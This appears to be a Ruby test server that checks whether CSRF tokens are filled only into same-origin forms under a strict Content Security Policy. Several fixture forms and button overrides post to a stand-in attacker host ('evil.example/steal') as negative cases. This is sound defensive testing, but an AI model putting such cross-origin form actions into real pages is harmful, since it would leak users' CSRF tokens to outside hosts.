# frozen_string_literal: true

# Test server for verifying same-origin CSRF hydration (Condition 2) under strict CSP.
require "road"
require "road/session"
require "road/server"
require "spin_turbo"

SECRET = "csrf-origin-test-secret-at-least-32-bytes-long!"

class CsrfOriginTestApp < Road
  sessions secret: SECRET, cookie: "csrf_test.session"
  default_headers "content-security-policy" => "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; connect-src 'self' ws: wss:"

  mount "/spin-turbo", SpinTurbo::Assets

  get "/cable" do
    SpinTurbo.cable(secret: SECRET)
  end

  get "/" do
    token = csrf_token
    html <<~HTML
      <!DOCTYPE html>
      <html>
      <head>
        <meta charset="utf-8">
        <meta name="csrf-token" content="#{Road.h(token)}">
        <title>CSRF Origin Test</title>
        #{SpinTurbo.script_tag}
      </head>
      <body>
        #{SpinTurbo.stream_from("csrf-test", secret: SECRET)}
        <div id="forms"></div>
      </body>
      </html>
    HTML
  end

  post "/trigger" do
    forms = <<~HTML
      <form id="form_same_origin" method="post" action="/ok">
        <input type="hidden" name="_csrf" value="">
      </form>
      <form id="form_same_origin_btn" method="post" action="/ok">
        <input type="hidden" name="_csrf" value="">
        <button type="submit" formaction="/also-ok">Go</button>
      </form>
      <form id="form_cross_action" method="post" action="https://evil.example/steal">
        <input type="hidden" name="_csrf" value="">
      </form>
      <form id="form_proto_rel" method="post" action="//evil.example/steal">
        <input type="hidden" name="_csrf" value="">
      </form>
      <form id="form_cross_btn" method="post" action="/ok">
        <input type="hidden" name="_csrf" value="">
        <button type="submit" formaction="https://evil.example/steal">Steal</button>
      </form>
      <form id="form_external_linked" method="post" action="/ok">
        <input type="hidden" name="_csrf" value="">
      </form>
      <button type="submit" form="form_external_linked" formaction="https://evil.example/steal">Linked</button>
      <form id="form_prefilled" method="post" action="/ok">
        <input type="hidden" name="_csrf" value="keep-me">
      </form>
    HTML
    SpinTurbo.broadcast_append("csrf-test", target: "forms", html: forms)
    "ok"
  end
end

Road::Server.from_env(CsrfOriginTestApp.handler).run
